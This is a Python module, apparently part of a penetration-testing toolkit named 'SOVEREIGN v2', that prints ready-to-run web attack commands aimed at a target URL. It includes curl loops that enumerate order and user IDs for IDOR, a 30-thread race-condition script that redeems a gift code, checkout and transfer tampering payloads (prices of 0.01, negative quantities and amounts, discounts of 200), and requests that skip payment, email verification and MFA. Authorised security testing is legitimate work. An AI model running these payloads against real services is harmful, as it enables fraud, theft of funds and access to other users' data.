"""SOVEREIGN v2 — Business Logic Deep Testing"""
import os

def S(t): print(f"\n\033[96m{'═'*58}\n  {t}\n{'═'*58}\033[0m")
def s(t): print(f"\n\033[94m  ▸ {t}\033[0m")
def C(c,d=""):
    if d: print(f"\033[90m    # {d}\033[0m")
    print(f"\033[93m    $ {c}\033[0m")
def I(t): print(f"\033[90m    {t}\033[0m")

def run(target, url, out):
    S("BUSINESS LOGIC — State Machine Approach")
    I("Map every workflow as states. Test illegal state transitions. Test boundary conditions.")

    s("IDOR — Systematic Object Reference Testing")
    I("Two-account method: create resources with each, swap IDs between accounts")
    idor_cmds = [
        f"# Collect all API calls with IDs using Burp — sort by parameter type",
        f"# Test numeric IDs: your ID = 1001, try 1000, 1002, 1003",
        f"for id in $(seq 10000 10020); do curl -s -o /dev/null -w \"$id %{{http_code}}\\n\" '{url}/api/v1/orders/'$id -H 'Authorization: Bearer ACCOUNT_A_TOKEN'; done",
        f"# Test GUIDs — are they sequential, time-based (v1), or truly random (v4)?",
        f"python3 -c \"import uuid; u=uuid.UUID('YOUR-GUID'); print('Version:', u.version)\"",
        f"# Test ALL methods — GET may be protected but PUT/DELETE may not",
        f"for m in GET PUT PATCH DELETE; do echo -n \"$m: \"; curl -s -X $m '{url}/api/v1/users/VICTIM_ID' -H 'Authorization: Bearer ATTACKER_TOKEN' -o /dev/null -w '%{{http_code}}'; echo; done",
        f"# Test body parameter IDOR — ID in body not just URL",
        f"curl -s -X POST '{url}/api/v1/message/send' -H 'Content-Type: application/json' -H 'Authorization: Bearer TOKEN' -d '{{\"to_user_id\":VICTIM_ID,\"message\":\"test\"}}'",
        f"# Parameter pollution IDOR",
        f"curl -s '{url}/api/v1/profile?user_id=YOUR_ID&user_id=VICTIM_ID' -H 'Authorization: Bearer TOKEN'",
    ]
    for cmd in idor_cmds:
        C(cmd) if not cmd.startswith("#") else I(cmd.lstrip("# "))

    s("Race Conditions — Parallel State Corruption")
    I("Find operations that: check a condition, then act on it. Hit them simultaneously.")
    race_script = f"""python3 << 'PYEOF'
import concurrent.futures, requests, time

TARGET_URL = "{url}/redeem"
SESSION_COOKIE = "YOUR_SESSION_COOKIE"
PAYLOAD = {{"code": "GIFT50"}}
PARALLEL = 30

def make_request(_):
    try:
        r = requests.post(TARGET_URL,
                         data=PAYLOAD,
                         cookies={{"session": SESSION_COOKIE}},
                         timeout=10)
        return r.status_code, r.text[:100]
    except Exception as e:
        return 0, str(e)

print(f"Launching {{PARALLEL}} parallel requests to {{TARGET_URL}}")
print(f"Payload: {{PAYLOAD}}")
print("-" * 50)

start = time.time()
with concurrent.futures.ThreadPoolExecutor(max_workers=PARALLEL) as ex:
    results = list(ex.map(make_request, range(PARALLEL)))

elapsed = time.time() - start
print(f"Completed in {{elapsed:.2f}}s")

success = [r for r in results if r[0] == 200]
print(f"\\nResults: {{len(success)}} successes out of {{PARALLEL}} requests")
if len(success) > 1:
    print("[!!!] RACE CONDITION CONFIRMED — multiple successful redemptions!")
for code, text in results:
    print(f"  {{code}}: {{text[:60]}}")
PYEOF"""
    C(race_script, "Race condition tester — modify TARGET_URL and PAYLOAD")

    s("Price & Parameter Manipulation")
    price_tests = [
        (f"curl -s -X POST '{url}/checkout' -H 'Content-Type: application/json' -H 'Cookie: SESSION' -d '{{\"items\":[{{\"id\":1,\"qty\":1,\"price\":0.01}}],\"total\":0.01}}'", "Price to 0.01"),
        (f"curl -s -X POST '{url}/checkout' -H 'Content-Type: application/json' -H 'Cookie: SESSION' -d '{{\"items\":[{{\"id\":1,\"qty\":-1}}]}}'", "Negative quantity"),
        (f"curl -s -X POST '{url}/checkout' -H 'Content-Type: application/json' -H 'Cookie: SESSION' -d '{{\"items\":[{{\"id\":1,\"qty\":1}}],\"discount\":200}}'", "Discount above 100%"),
        (f"curl -s -X POST '{url}/checkout' -H 'Content-Type: application/json' -H 'Cookie: SESSION' -d '{{\"items\":[{{\"id\":1,\"qty\":2147483648}}]}}'", "Integer overflow quantity"),
        (f"curl -s -X POST '{url}/transfer' -H 'Content-Type: application/json' -H 'Cookie: SESSION' -d '{{\"to\":\"victim\",\"amount\":-100}}'", "Negative transfer amount"),
    ]
    for cmd, desc in price_tests:
        C(cmd, desc)

    s("Workflow Step Bypass")
    I("Map the full workflow. Try accessing each step without completing previous ones.")
    workflow_cmds = [
        f"# Email verification bypass — go directly to dashboard without verifying",
        f"curl -s '{url}/dashboard' -H 'Cookie: UNVERIFIED_SESSION'",
        f"# Payment step bypass — go to order confirmation without paying",
        f"curl -s '{url}/order/success' -H 'Cookie: SESSION'",
        f"# Admin approval bypass — access pending resource by direct ID",
        f"curl -s '{url}/api/v1/documents/PENDING_DOC_ID' -H 'Authorization: Bearer TOKEN'",
        f"# Skip MFA — go to post-MFA URL with pre-MFA session",
        f"curl -s '{url}/home' -H 'Cookie: PRE_MFA_SESSION'",
    ]
    for cmd in workflow_cmds:
        C(cmd) if not cmd.startswith("#") else I(cmd.lstrip("# "))

    print(f"\n\033[92m[✓] Business logic analysis complete\033[0m")
